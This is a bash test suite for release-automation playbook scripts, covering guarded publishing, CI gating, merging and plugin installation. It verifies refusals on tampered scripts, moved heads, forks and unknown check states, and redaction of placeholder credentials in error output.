expect "preflight refuses changed scripts" 1 "differ from origin/main" ship-preflight.sh $B
expect "check.sh refuses changed scripts before running npm" 1 "differ from origin/main" check.sh $B
expect "snapshot refuses changed scripts" 1 "differ from origin/main" snapshot.sh $B
expect "preflight allows changed scripts when told to" 0 "0 commit" ship-preflight.sh $B PLAYBOOK_INPUT_ALLOW_SCRIPT_CHANGES=yes
git -C "$T/repo" checkout -q -- playbooks/scripts/lib.sh
# A file git is told to assume unchanged hides an edit from the comparison: the guard refuses it.
command git update-index --assume-unchanged playbooks/scripts/lib.sh; echo "# hidden edit" >>playbooks/scripts/lib.sh
expect "preflight refuses a script git is told to assume unchanged" 1 "assume some files unchanged" ship-preflight.sh $B
expect "check.sh refuses a script git is told to assume unchanged" 1 "assume some files unchanged" check.sh $B
command git update-index --no-assume-unchanged playbooks/scripts/lib.sh; command git -C "$T/repo" checkout -q -- playbooks/scripts/lib.sh
echo s=1 >.env; expect "snapshot refuses .env in the tree" 1 "look like secrets" snapshot.sh $B; rm .env
expect "snapshot ok" 0 "note.txt" snapshot.sh $B
tree=$(jq -r .outputs.tree <<<"$last"); abranch=$(jq -r .outputs.approved_branch <<<"$last"); ahead=$(jq -r .outputs.approved_head <<<"$last"); arepo=$(jq -r .outputs.approved_repo <<<"$last")
check "snapshot records the repository of origin (approved_repo) for publish and merge to compare with" '[ "$arepo" = o/r ]'
check "snapshot left the index alone" '[ -z "$(git diff --cached --name-only)" ]'
check "snapshot recorded branch and head" '[ "$abranch" = feat/x ] && [ "$ahead" = "$(git rev-parse HEAD)" ]'
P=($B PLAYBOOK_INPUT_APPROVED_REPO="$arepo" PLAYBOOK_INPUT_TREE="$tree" PLAYBOOK_INPUT_APPROVED_BRANCH="$abranch" PLAYBOOK_INPUT_APPROVED_HEAD="$ahead" PLAYBOOK_INPUT_PR_TITLE="Add note" PLAYBOOK_INPUT_COMMIT_MESSAGE="Add note" "PLAYBOOK_INPUT_PR_BODY=line1
line2")
echo sneaky >extra.txt; expect "publish refuses a changed tree" 1 "changed since approval" publish.sh "${P[@]}"; rm extra.txt
git switch -q -c other; expect "publish refuses another branch" 1 "was approved" publish.sh "${P[@]}"; git switch -q feat/x; git -C "$T/repo" branch -q -D other
git commit -q --allow-empty -m moved; expect "publish refuses a moved head" 1 "moved since approval" publish.sh "${P[@]}"; git -C "$T/repo" reset -q --soft "$ahead"
expect "publish refuses when origin is another repository than the approved one (a fork)" 1 "other/x" publish.sh "${P[@]}" PLAYBOOK_INPUT_APPROVED_REPO=other/x
check "nothing committed after refusals" '[ "$(git rev-list --count origin/main..HEAD)" = 0 ]'
# S9 row 2: with push.followTags set, a local annotated tag on the pushed history must not travel with the branch.
# The tag must sit on a commit the push sends, so a hook tags the commit publish creates (a tag on a commit origin already has is never followed).
git config push.followTags true
check "fixture: push.followTags is set" '[ "$(git config push.followTags)" = true ]'
printf '#!/bin/sh\ngit tag -a v9.9.9 -m unapproved HEAD\n' >.git/hooks/post-commit; chmod +x .git/hooks/post-commit
expect "publish ok" 0 '"pr_number":7' publish.sh "${P[@]}"
rm -f .git/hooks/post-commit
check "fixture: the hook made an annotated tag on the commit that was pushed" '[ "$(git cat-file -t refs/tags/v9.9.9)" = tag ] && [ "$(git rev-parse "v9.9.9^{commit}")" = "$(git ls-remote origin refs/heads/feat/x | cut -f1)" ]'
check "publish did not push a local annotated tag although push.followTags is set (origin answered, so an empty list is real)" '[ -n "$(git ls-remote origin refs/heads/feat/x)" ] && [ -z "$(git ls-remote --tags origin v9.9.9)" ]'
git tag -d v9.9.9 >/dev/null; git config --unset push.followTags
sha=$(jq -r .outputs.head_sha <<<"$last")
check "pushed the approved commit" '[ "$(git ls-remote origin refs/heads/feat/x | cut -f1)" = "$sha" ]'
expect "publish rerun reuses the PR" 0 "reused" publish.sh "${P[@]}"
pushed=$(git rev-parse HEAD)
merge_commit=$(git commit-tree "$(git rev-parse 'HEAD^{tree}')" -p "$ahead" -p "$(git commit-tree "$(git rev-parse 'HEAD^{tree}')" -m other)" -m "merge")
git -C "$T/repo" reset -q --hard "$merge_commit"
expect "publish refuses a merge commit on the approved head" 1 "moved since approval" publish.sh "${P[@]}"
git -C "$T/repo" reset -q --hard "$pushed"
cp "$FAKE/prs.json" "$FAKE/prs.one"
echo '[{"number":7,"url":"u","isCrossRepository":false},{"number":8,"url":"v","isCrossRepository":false}]' >"$FAKE/prs.json"
expect "publish refuses two PRs" 1 "found 2" publish.sh "${P[@]}"
cp "$FAKE/prs.one" "$FAKE/prs.json"

# The verified commit is what gets pushed (a git that advances the branch just before the push stands in
# for another process), and a retry accepts only a commit with the approved message.
mkdir -p "$T/pushrace"
printf '#!/usr/bin/env bash\nsub=$1; [ "$1" = -c ] && sub=$3\nif [ "$sub" = push ] && [ -f "%s/advance" ]; then rm "%s/advance"; b=$(git branch --show-current); git update-ref "refs/heads/$b" "$(git commit-tree "$(git rev-parse "HEAD^{tree}")" -p HEAD -m raced)"; fi\nexec %s "$@"\n' "$FAKE" "$FAKE" "$(command -v git)" >"$T/pushrace/git"
chmod +x "$T/pushrace/git"
git switch -q -C feat/y origin/main
echo y >y.txt
expect "snapshot of a second branch" 0 "y.txt" snapshot.sh $B
ytree=$(jq -r .outputs.tree <<<"$last"); yhead=$(jq -r .outputs.approved_head <<<"$last")
# Leading blank lines, a run of blank lines and trailing blanks: git commit -F stores it normalised.
ymsg=$'\n\nAdd y\n\n\nBody line  \n\n'
PY=($B PLAYBOOK_INPUT_APPROVED_REPO=o/r PLAYBOOK_INPUT_TREE="$ytree" PLAYBOOK_INPUT_APPROVED_BRANCH=feat/y PLAYBOOK_INPUT_APPROVED_HEAD="$yhead" PLAYBOOK_INPUT_PR_TITLE="Add y" "PLAYBOOK_INPUT_COMMIT_MESSAGE=$ymsg" PLAYBOOK_INPUT_PR_BODY=b)
touch "$FAKE/advance"
expect "publish pushes the verified commit although the branch moved before the push" 0 '"pr_number":7' publish.sh "${PY[@]}" PATH="$T/pushrace:$PATH"
ysha=$(jq -r .outputs.head_sha <<<"$last")
check "the branch did move after the checks" '[ "$(git rev-parse HEAD)" != "$ysha" ] && [ "$(git rev-parse "$ysha^")" = "$yhead" ]'
check "the remote branch is the verified commit, not the moved tip" '[ "$(git ls-remote origin refs/heads/feat/y | cut -f1)" = "$ysha" ]'
git -C "$T/repo" reset -q --hard "$ysha"
expect "publish rerun accepts the commit with the approved message although git normalised it" 0 "reused" publish.sh "${PY[@]}"
other=$(git commit-tree "$ytree" -p "$yhead" -m "other message")
git -C "$T/repo" reset -q --soft "$other"
expect "publish refuses a single commit on the approved head with the approved tree and another message" 1 "moved since approval" publish.sh "${PY[@]}"
check "that refusal pushed nothing" '[ "$(git ls-remote origin refs/heads/feat/y | cut -f1)" = "$ysha" ]'
git switch -q feat/x && git -C "$T/repo" branch -q -D feat/y && git push -q origin :refs/heads/feat/y
cp "$FAKE/prs.one" "$FAKE/prs.json"

C=(PLAYBOOK_INPUT_PR_NUMBER=7 PLAYBOOK_INPUT_HEAD_SHA="$sha" PLAYBOOK_INPUT_APPROVED_REPO=o/r $B)
view() { jq -n --arg sha "${3:-$sha}" --argjson roll "$1" --arg m "${2:-MERGEABLE}" --arg base "${4:-main}" \
  '{state: "OPEN", baseRefName: $base, headRefOid: $sha, mergeable: $m, url: "U", statusCheckRollup: $roll, mergeCommit: null}' >"$FAKE/view.json"; }
# A check run as the rollup lists it: display name, workflowName, status, conclusion and a details URL (default: a
# check-run page; an external scanner has a URL of its own). The scripts match a check by name AND workflowName and make no gh api call.
cr() { # cr <name> <workflowName> <status> <conclusion> [details url]
  jq -cn --arg n "$1" --arg w "$2" --arg s "$3" --arg c "$4" --arg u "${5:-https://github.com/o/r/runs/101}" \
    '{__typename: "CheckRun", name: $n, workflowName: $w, status: $s, conclusion: $c, detailsUrl: $u}'
}
ok=$(cr check CI COMPLETED SUCCESS)
view '[]'; expect "ci: no checks yet" 75 "waiting for required" wait-ci.sh "${C[@]}"
view "[$(cr check CI IN_PROGRESS "")]"; expect "ci: running" 75 "still running" wait-ci.sh "${C[@]}"
view "[$(cr codecov CI COMPLETED SUCCESS)]"; expect "ci: an unrelated success is not green" 75 "required check" wait-ci.sh "${C[@]}"
view "[$(cr check CI COMPLETED SKIPPED)]"; HARNESS_OC=red expect "ci: a skipped required check is red" 0 '"outcome":"red"' wait-ci.sh "${C[@]}"
view "[$(cr check CI COMPLETED FAILURE)]"; HARNESS_OC=red expect "ci: failure is red" 0 '"outcome":"red"' wait-ci.sh "${C[@]}"
# A matrix can fail dozens of jobs: the final line must stay parsable (the plugin keeps the last 4000 UTF-16 units).
many=$(cr check CI COMPLETED FAILURE); for i in $(seq 1 80); do many+=",$(cr "test (ubuntu-latest, node-20, shard-$i, with-a-long-matrix-name)" CI COMPLETED FAILURE)"; done
view "[$many]"; HARNESS_OC=red expect "ci: eighty failed jobs are red" 0 '"outcome":"red"' wait-ci.sh "${C[@]}"
check "that line is short, parses and counts the names left out" '[ "$(bytes "$last")" -lt 1000 ] && jq -e ".outcome == \"red\"" <<<"$last" >/dev/null && grep -q "more)" <<<"$last"'
check "that line still names the required check that failed" 'grep -q "check" <<<"$last"'
long=$(printf 'n%.0s' $(seq 1 5000))
view "[$ok,$(cr "$long" CI COMPLETED FAILURE)]"; HARNESS_OC=red expect "ci: one very long check name is red" 0 '"outcome":"red"' wait-ci.sh "${C[@]}"
check "that line is short and parses" '[ "$(bytes "$last")" -lt 1000 ] && jq -e ".outcome == \"red\"" <<<"$last" >/dev/null'
view "[$ok]"; jq --arg u "https://example.invalid/$(printf 'u%.0s' $(seq 1 5000))" '.url = $u' "$FAKE/view.json" >"$FAKE/v" && mv "$FAKE/v" "$FAKE/view.json"
HARNESS_OC=green expect "ci: a very long url does not lengthen a green line" 0 '"outcome":"green"' wait-ci.sh "${C[@]}"
check "that line is short too" '[ "$(bytes "$last")" -lt 1000 ]'
view '[]'; jq --arg u "https://example.invalid/$(printf 'u%.0s' $(seq 1 5000))" '.url = $u' "$FAKE/view.json" >"$FAKE/v" && mv "$FAKE/v" "$FAKE/view.json"
expect "ci: many required checks missing keep the waiting message short" 75 "waiting for required" wait-ci.sh "${C[@]}" PLAYBOOK_INPUT_REQUIRED_CHECKS="$(printf 'required-check-%s,' $(seq 1 100))"
check "that message is clipped" '[ "$(bytes "$lastout")" -lt 1000 ]'
# gh failing with a credential URL on stderr: the plugin-visible stderr is redacted.
echo "fatal: unable to access 'https://oauth2:wc1t0k@github.com/o/r.git/'" >"$FAKE/gh_stderr"
expect "ci: a failing gh is retried" 75 "gh pr view failed" wait-ci.sh "${C[@]}"
check "ci: the credential gh printed is hidden on stderr" 'grep -q "unable to access" "$FAKE/err" && ! grep -q wc1t0k "$FAKE/err" && grep -q "https://\*\*\*@github.com" "$FAKE/err"'
rm "$FAKE/gh_stderr"
view '[{"__typename":"StatusContext","context":"check","state":"PENDING"}]'; expect "ci: pending status" 75 "still running" wait-ci.sh "${C[@]}"
view '[{"__typename":"StatusContext","context":"check","state":"ERROR"}]'; expect "ci: an errored commit status named check is not the CI job either" 75 "waiting for required check" wait-ci.sh "${C[@]}"
view "[$ok,{\"__typename\":\"StatusContext\",\"context\":\"deploy\",\"state\":\"ERROR\"}]"; HARNESS_OC=red expect "ci: an errored commit status of another context is red" 0 '"outcome":"red"' wait-ci.sh "${C[@]}"
view '[{"__typename":"StatusContext","context":"check","state":"SUCCESS"}]'; expect "ci: a commit status named check is not the CI job" 75 "waiting for required check" wait-ci.sh "${C[@]}"
view "[$(cr check Other COMPLETED SUCCESS)]"; expect "ci: a check run of another workflow is not green" 75 "waiting for required check" wait-ci.sh "${C[@]}"
# EVERY entry of the rollup counts: an external check (a scanner whose details URL is not a workflow run) that fails or
# is still running is not dropped, and an entry of a shape nobody knows is never green.
ext=https://scanner.example.com/scan/9
view "[$ok,$(cr security-scan "" COMPLETED FAILURE "$ext")]"; HARNESS_OC=red expect "ci: a failing check run whose details URL is not an Actions run keeps CI red" 0 '"outcome":"red"' wait-ci.sh "${C[@]}"
check "that red line names the external check" 'grep -q security-scan <<<"$last"'
view "[$ok,$(cr security-scan "" IN_PROGRESS "" "$ext")]"; expect "ci: a running check run whose details URL is not an Actions run keeps CI pending" 75 "still running" wait-ci.sh "${C[@]}"
view "[$ok,$(cr security-scan "" COMPLETED FAILURE "")]"; HARNESS_OC=red expect "ci: a failing check run without any details URL keeps CI red" 0 '"outcome":"red"' wait-ci.sh "${C[@]}"
view "[$(cr check "" COMPLETED SUCCESS "$ext")]"; expect "ci: a same-named check of another provider is not the CI job" 75 "waiting for required check" wait-ci.sh "${C[@]}"
view "[$ok,$(cr security-scan "" COMPLETED FAILURE "$ext")]"; expect "merge refuses while an external check is red" 1 "not green now" merge-pr.sh "${C[@]}"
for odd in '"surprise"' '42' 'null' '{}' '{"name":"mystery"}' '{"__typename":"NewKind","name":"x","detailsUrl":"https://x.example"}' '[]'; do
  view "[$ok,$odd]"; expect "ci: an entry of unknown shape ($odd) next to a green required check is not green" 75 "still running" wait-ci.sh "${C[@]}"
  view "[$ok,$odd]"; expect "merge refuses an entry of unknown shape ($odd) next to a green required check" 1 "not green now" merge-pr.sh "${C[@]}"
done
view "[$ok,$(cr external "" COMPLETED "" "$ext")]"; HARNESS_OC=red expect "ci: a finished check run with no conclusion is unknown, so CI is not green" 0 '"outcome":"red"' wait-ci.sh "${C[@]}"
view "[$ok,$(cr external "" COMPLETED "" "$ext")]"; expect "merge refuses a finished check run with no conclusion" 1 "not green now" merge-pr.sh "${C[@]}"
view '["surprise"]'; expect "ci: nothing but an entry of unknown shape is not green either" 75 "still running" wait-ci.sh "${C[@]}"
view "[$ok]"; jq 'del(.statusCheckRollup)' "$FAKE/view.json" >"$FAKE/v" && mv "$FAKE/v" "$FAKE/view.json"; expect "ci: a pull request without any rollup is not green" 75 "waiting for required check" wait-ci.sh "${C[@]}"
check "the CI cases made no gh api call (the check is matched by display names, no workflow lookup)" '! grep -q "^gh api" "$FAKE/log"'
view "[$ok]"; HARNESS_OC=green expect "ci: the required check of the CI workflow is green" 0 '"outcome":"green"' wait-ci.sh "${C[@]}"
view "[$ok,$(cr lint CI COMPLETED SKIPPED)]"; HARNESS_OC=green expect "ci: green, an optional check may be skipped" 0 '"outcome":"green"' wait-ci.sh "${C[@]}"
view "[$ok]" CONFLICTING; expect "ci: conflict" 1 "conflicts" wait-ci.sh "${C[@]}"
view "[$ok]" MERGEABLE "$(git rev-parse origin/main)"; expect "ci: an older head is GitHub lag, wait" 75 "older head" wait-ci.sh "${C[@]}"
unrelated=$(git commit-tree "$(git rev-parse 'HEAD^{tree}')" -m unrelated)
view "[$ok]" MERGEABLE "$unrelated"; expect "ci: a head that is not ours" 1 "not the approved" wait-ci.sh "${C[@]}"
view "[$ok]" MERGEABLE "$sha" dev; expect "ci: retargeted" 1 "now targets dev" wait-ci.sh "${C[@]}"
view "[$ok]" MERGEABLE "$sha" dev; expect "merge refuses a retargeted PR" 1 "targets dev" merge-pr.sh "${C[@]}"
view "[$ok]"; expect "merge refuses a moved head" 1 "moved past" merge-pr.sh PLAYBOOK_INPUT_PR_NUMBER=7 PLAYBOOK_INPUT_HEAD_SHA=deadbeef PLAYBOOK_INPUT_APPROVED_REPO=o/r $B
view "[$ok]" MERGEABLE "$sha" dev; jq '.state = "MERGED"' "$FAKE/view.json" >"$FAKE/v" && mv "$FAKE/v" "$FAKE/view.json"
expect "merge does not report an already merged PR of another base" 1 "not the approved main" merge-pr.sh "${C[@]}"
view "[$ok]"
# gh pr merge retargets the PR as it merges: the base is checked again afterwards.
touch "$FAKE/merge-retargets"
expect "merge notices a PR merged into another base and says the merge may have happened" 1 "may already have happened into dev" merge-pr.sh "${C[@]}"
rm -f "$FAKE/merge-retargets"
view "[$ok]"
merges=$(grep -c "^gh pr merge" "$FAKE/log" || true)
view "[$(cr check CI COMPLETED FAILURE)]"; expect "merge looks at CI again and refuses a required check that is red now" 1 "not green now" merge-pr.sh "${C[@]}"
view "[$(cr check Other COMPLETED SUCCESS)]"; expect "merge refuses a green check of another workflow" 1 "not green now" merge-pr.sh "${C[@]}"
check "those refusals did not merge" '[ "$(grep -c "^gh pr merge" "$FAKE/log" || true)" = "$merges" ]'
view "[$ok]"
merges=$(grep -c "^gh pr merge" "$FAKE/log" || true)
expect "merge refuses when origin is another repository than the approved one (a fork)" 1 "other/x" merge-pr.sh "${C[@]}" PLAYBOOK_INPUT_APPROVED_REPO=other/x
check "that refusal did not merge" '[ "$(grep -c "^gh pr merge" "$FAKE/log" || true)" = "$merges" ]'
expect "merge ok" 0 '"merge_commit":"abc"' merge-pr.sh "${C[@]}"
expect "merge rerun" 0 '"merge_commit":"abc"' merge-pr.sh "${C[@]}"
expect "merge compares the approved repository case-insensitively" 0 '"merge_commit":"abc"' merge-pr.sh "${C[@]}" PLAYBOOK_INPUT_APPROVED_REPO=O/R
# GH_REPO must not send a gate's CI or merge to another repository (a fork with the same numbered PR).
view "[$ok]"
expect "ci refuses a GH_REPO naming another repository" 1 "GH_REPO" wait-ci.sh "${C[@]}" GH_REPO=other/x
expect "merge refuses a GH_REPO naming another repository" 1 "GH_REPO" merge-pr.sh "${C[@]}" GH_REPO=other/x
expect "publish refuses a GH_REPO naming another repository" 1 "GH_REPO" publish.sh "${P[@]}" GH_REPO=other/x
HARNESS_OC=green expect "ci accepts a GH_REPO that names the origin" 0 '"outcome":"green"' wait-ci.sh "${C[@]}" GH_REPO=o/r
expect "ci refuses an origin URL it cannot read owner/repo from" 1 "owner/repo" wait-ci.sh "${C[@]}" PATH="$T/realgit:$PATH"
check "merge pinned to the head" 'grep -q -- "--match-head-commit $sha" "$FAKE/log"'

echo "## live-test"
git tag -a annot -m a origin/main && git push -q origin annot
reset_p() { jq -n --arg r "https://github.com/o/r.git" '[{id: "x-dev", remote: $r, commit: "old", status: "running", enabled: true}]' >"$FAKE/plugins.json"; }
I=PLAYBOOK_INPUT_PLUGIN_ID=x-dev
reset_p
expect "resolve a branch" 0 "$sha" resolve-ref.sh PLAYBOOK_INPUT_REF=feat/x
expect "resolve an annotated tag to its commit" 0 "$(git rev-parse origin/main)" resolve-ref.sh PLAYBOOK_INPUT_REF=annot
expect "resolve refuses an unknown ref" 1 "no branch or tag" resolve-ref.sh PLAYBOOK_INPUT_REF=nope
expect "resolve refuses a commit id origin does not have" 1 "does not have the commit" resolve-ref.sh PLAYBOOK_INPUT_REF=aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa
expect "install refuses a commit id origin does not have" 1 "does not have the commit" install-plugin.sh PLAYBOOK_INPUT_REF=aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa $I
# A branch that moved on origin after this clone last fetched: the commit it names is not local yet.
git clone -q "$T/origin.git" "$T/racer"
git -C "$T/racer" -c user.name=t -c user.email=t@example.invalid commit -q --allow-empty -m "newer"
git -C "$T/racer" push -q origin HEAD:refs/heads/race-a HEAD:refs/heads/race-b
rsha=$(git -C "$T/racer" rev-parse HEAD)
check "the raced commit is not local yet" '! git cat-file -e "$rsha^{commit}" 2>/dev/null'
expect "resolve fetches a commit that its branch moved to" 0 "$rsha" resolve-ref.sh PLAYBOOK_INPUT_REF=race-a
check "the resolved commit exists locally" 'git cat-file -e "$rsha^{commit}"'
git update-ref -d refs/remotes/origin/race-b; git update-ref -d refs/remotes/origin/race-a; git gc -q --prune=now 2>/dev/null
expect "resolve gets a full commit id that is only on origin" 0 "$rsha" resolve-ref.sh PLAYBOOK_INPUT_REF="$rsha"
check "that commit exists locally too" 'git cat-file -e "$rsha^{commit}"'
# A commit made here and never pushed is not on origin: the installer could not fetch it.
lsha=$(git commit-tree "$(git rev-parse 'HEAD^{tree}')" -p HEAD -m "local only")
expect "resolve refuses a local commit that was never pushed" 1 "not on origin, push it first" resolve-ref.sh PLAYBOOK_INPUT_REF="$lsha"
expect "install refuses a local commit that was never pushed" 1 "not on origin, push it first" install-plugin.sh PLAYBOOK_INPUT_REF="$lsha" $I
git push -q origin "$lsha:refs/heads/pushed-once"
expect "resolve accepts that commit once it is on an origin branch" 0 "$lsha" resolve-ref.sh PLAYBOOK_INPUT_REF="$lsha"
# Deleted on the origin itself (another user), so this clone still holds a stale remote-tracking ref.
git -C "$T/origin.git" update-ref -d refs/heads/pushed-once
check "this clone still has the stale remote-tracking ref" 'git rev-parse -q --verify refs/remotes/origin/pushed-once >/dev/null'
expect "resolve refuses it again when the branch was deleted on origin" 1 "not on origin, push it first" resolve-ref.sh PLAYBOOK_INPUT_REF="$lsha"
check "the deleted branch's remote-tracking ref was pruned" '! git rev-parse -q --verify refs/remotes/origin/pushed-once >/dev/null'
# A commit that only a tag holds (its branch was deleted): the ref advertised is a tag, so the tag is fetched and accepted;
# the raw commit id has no branch to be contained in and is still refused.
tsha=$(git commit-tree "$(git rev-parse 'HEAD^{tree}')" -p HEAD -m "only a tag holds this")
git push -q origin "$tsha:refs/heads/tag-only-branch" && git tag -a tagonly -m t "$tsha" && git push -q origin refs/tags/tagonly && git push -q origin :refs/heads/tag-only-branch
git tag -d tagonly >/dev/null; git update-ref -d refs/remotes/origin/tag-only-branch 2>/dev/null
check "no branch of origin holds that commit, only the tag" '[ -z "$(git ls-remote --heads origin | grep "$tsha")" ] && git ls-remote --tags origin tagonly | grep -q "refs/tags/tagonly"'
expect "resolve accepts an annotated tag on a commit no branch contains" 0 "$tsha" resolve-ref.sh PLAYBOOK_INPUT_REF=tagonly
expect "resolve refuses the raw commit id of that commit (no branch contains it)" 1 "not on origin, push it first" resolve-ref.sh PLAYBOOK_INPUT_REF="$tsha"
# The approved test installs: resolve-ref's output (the raw commit) goes to the install step together with the ref that was
# requested, and both scripts apply one rule: a tag on origin that still resolves to exactly that commit is enough.
reset_p
expect "resolve the tag-only commit again for the install step" 0 "$tsha" resolve-ref.sh PLAYBOOK_INPUT_REF=tagonly
resolved=$(jq -r .outputs.commit <<<"$last")
expect "install accepts the resolved commit of a tag-only tag when told the requested ref was that tag" 0 "\"installed_commit\":\"$tsha\"" install-plugin.sh PLAYBOOK_INPUT_REF="$resolved" PLAYBOOK_INPUT_REQUESTED_REF=tagonly $I
check "the plugin now runs the tag-only commit" '[ "$(jq -r ".[0].commit" "$FAKE/plugins.json")" = "$tsha" ]'
reset_p; : >"$FAKE/log"
expect "install still refuses the raw commit id of a commit no branch contains (no requested ref)" 1 "not on origin, push it first" install-plugin.sh PLAYBOOK_INPUT_REF="$tsha" $I
expect "install still refuses it when the requested ref is that raw commit id" 1 "not on origin, push it first" install-plugin.sh PLAYBOOK_INPUT_REF="$tsha" PLAYBOOK_INPUT_REQUESTED_REF="$tsha" $I
expect "install refuses it when the requested ref is a branch name (only a tag lets it through)" 1 "not on origin, push it first" install-plugin.sh PLAYBOOK_INPUT_REF="$tsha" PLAYBOOK_INPUT_REQUESTED_REF=feat/x $I
expect "install refuses a requested tag that does not exist on origin" 1 "not on origin, push it first" install-plugin.sh PLAYBOOK_INPUT_REF="$tsha" PLAYBOOK_INPUT_REQUESTED_REF=no-such-tag $I
# Another commit no branch holds, made and pushed to a throwaway branch that is then deleted (only a local copy is left).
tsha2=$(git commit-tree "$(git rev-parse 'HEAD^{tree}')" -p HEAD -m "a second commit nothing holds")
git push -q origin "$tsha2:refs/heads/tag-two-branch" && git push -q origin :refs/heads/tag-two-branch; git update-ref -d refs/remotes/origin/tag-two-branch 2>/dev/null
expect "install refuses another commit when the requested tag points at the first one" 1 "not on origin, push it first" install-plugin.sh PLAYBOOK_INPUT_REF="$tsha2" PLAYBOOK_INPUT_REQUESTED_REF=tagonly $I
# The tag moved to another commit between the resolve and the install: the old commit is no longer what the tag names.
git tag -a -f tagonly -m moved "$tsha2" >/dev/null && git push -q -f origin refs/tags/tagonly && git tag -d tagonly >/dev/null
expect "install refuses the resolved commit when the tag moved to another commit meanwhile" 1 "not on origin, push it first" install-plugin.sh PLAYBOOK_INPUT_REF="$tsha" PLAYBOOK_INPUT_REQUESTED_REF=tagonly $I
check "those refusals changed nothing in paseo" '! grep -q "^paseo plugin \(update\|install\)" "$FAKE/log" && [ "$(jq -r ".[0].commit" "$FAKE/plugins.json")" = old ]'
expect "install accepts the commit the moved tag names now" 0 "\"installed_commit\":\"$tsha2\"" install-plugin.sh PLAYBOOK_INPUT_REF="$tsha2" PLAYBOOK_INPUT_REQUESTED_REF=tagonly $I
git push -q origin ":refs/tags/tagonly"
reset_p
# A tag name used, deleted on origin and used again in a form that git cannot store next to the old private ref
# (build, then build/next): both must resolve on the same checkout.
git tag build origin/main && git push -q origin refs/tags/build && git tag -d build >/dev/null
expect "resolve the tag build" 0 "$(git rev-parse origin/main)" resolve-ref.sh PLAYBOOK_INPUT_REF=build
git push -q origin ":refs/tags/build"
git tag build/next origin/main && git push -q origin refs/tags/build/next && git tag -d build/next >/dev/null
expect "resolve the tag build/next after build was deleted on origin" 0 "$(git rev-parse origin/main)" resolve-ref.sh PLAYBOOK_INPUT_REF=build/next
expect "install the tag build/next on the same checkout too" 0 "$(git rev-parse origin/main)" install-plugin.sh PLAYBOOK_INPUT_REF=build/next $I
git push -q origin ":refs/tags/build/next"
reset_p
echo "# edit" >>playbooks/scripts/lib.sh
expect "resolve refuses changed scripts" 1 "differ from origin/main" resolve-ref.sh PLAYBOOK_INPUT_REF=feat/x
expect "install refuses changed scripts" 1 "differ from origin/main" install-plugin.sh PLAYBOOK_INPUT_REF="$sha" $I
git -C "$T/repo" checkout -q -- playbooks/scripts/lib.sh
# A restore refused because main's scripts changed meanwhile: the plugin stays put, and the message says how to restore by hand.
echo "# edit" >>tests/playbook-scripts.test.mjs
updates=$(grep -c "paseo plugin update" "$FAKE/log" || true)
expect "restore refused by the guard says the plugin is still on the test commit" 1 "MAY still run the test commit $sha" install-plugin.sh PLAYBOOK_INPUT_REF=main PLAYBOOK_INPUT_EXPECT_COMMIT="$sha" $I
check "that refusal gives the manual restore command" 'grep -q "paseo plugin update x-dev --ref main" <<<"$lastout $(cat "$FAKE/err")"'
check "that refusal changed nothing in paseo" '[ "$(grep -c "paseo plugin update" "$FAKE/log" || true)" = "$updates" ]'
# The same refusal while the plugin runs a THIRD commit: the message must not claim the test commit, must show what paseo
# plugin ls reports, and must put the check before the manual command; paseo is only read.
third=3333333333333333333333333333333333333333
cp "$FAKE/plugins.json" "$FAKE/plugins.keep"
jq --arg c "$third" '.[0].commit = $c' "$FAKE/plugins.keep" >"$FAKE/plugins.json"
: >"$FAKE/log"
expect "restore refused by the guard while the plugin runs a third commit" 1 "MAY still run the test commit $sha" install-plugin.sh PLAYBOOK_INPUT_REF=main PLAYBOOK_INPUT_EXPECT_COMMIT="$sha" $I
msg="$lastout $(cat "$FAKE/err")"
check "that message shows the third commit paseo plugin ls reports" 'grep -q "$third" <<<"$msg"'
check "that message does not claim the plugin is on the test commit" '! grep -qi "still on the test commit\|is on the test commit\|is still on" <<<"$msg"'
check "that message puts the check with paseo plugin ls before the update command" 'pre=${msg%%paseo plugin update x-dev*}; [ "$pre" != "$msg" ] && [[ "$pre" == *"check with paseo plugin ls that x-dev still runs $sha"* ]]'
check "paseo was only read (plugin ls), never updated or installed" 'grep -q "^paseo plugin ls" "$FAKE/log" && ! grep -q "^paseo plugin \(update\|install\)" "$FAKE/log"'
# Only the entry of this plugin is shown: thirty other plugins ahead of it in the listing (it sits below line 20 of the whole
# listing) are not copied into the run history, and a credential in its remote is hidden before anything is cut.
jq --arg c "$third" '[range(0; 30) | {id: "unrelated-plugin-\(.)", remote: "https://u:l1stcr3d@example.invalid/x.git", commit: "ffff", status: "running"}] + [.[0] | .commit = $c | .remote = "https://user:entrycr3d@github.com/o/r.git"]' "$FAKE/plugins.keep" >"$FAKE/plugins.json"
expect "restore refused by the guard shows this plugin's entry although thirty other plugins come first" 1 "MAY still run the test commit $sha" install-plugin.sh PLAYBOOK_INPUT_REF=main PLAYBOOK_INPUT_EXPECT_COMMIT="$sha" $I
msg="$lastout $(cat "$FAKE/err")"
check "that message shows the third commit of this plugin although it is below line 20 of the listing" 'grep -q "$third" <<<"$msg"'
check "that message copies no other plugin of the daemon into the run history" '! grep -q "unrelated-plugin" <<<"$msg" && ! grep -q l1stcr3d <<<"$msg"'
check "that message hides the credential in this plugin's remote" '! grep -q entrycr3d <<<"$msg"'
echo "Error: cannot reach the daemon at https://admin:d43m0ncr3d@127.0.0.1:6767" >"$FAKE/ls_fail"
expect "restore refused by the guard while paseo plugin ls fails says the lookup failed" 1 "lookup failed" install-plugin.sh PLAYBOOK_INPUT_REF=main PLAYBOOK_INPUT_EXPECT_COMMIT="$sha" $I
msg="$lastout $(cat "$FAKE/err")"
check "that message still says the restore was refused, and does not show an entry or the daemon's credential" 'grep -q "was not changed" <<<"$msg" && ! grep -q d43m0ncr3d <<<"$msg" && ! grep -q "\"commit\"" <<<"$msg"'
rm "$FAKE/ls_fail"
mv "$FAKE/plugins.keep" "$FAKE/plugins.json"
git -C "$T/repo" checkout -q -- tests/playbook-scripts.test.mjs
expect "install refuses a non -dev id" 1 "ending in -dev" install-plugin.sh PLAYBOOK_INPUT_REF="$sha" PLAYBOOK_INPUT_PLUGIN_ID=x
expect "install pins a commit" 0 '"previous_commit":"old"' install-plugin.sh PLAYBOOK_INPUT_REF="$sha" $I
check "install gave paseo the commit" 'grep -q -- "--ref $sha" "$FAKE/log" && ! grep -q -- "--ref feat/x" "$FAKE/log"'
check "the plugin now runs that commit" '[ "$(jq -r ".[0].commit" "$FAKE/plugins.json")" = "$sha" ]'
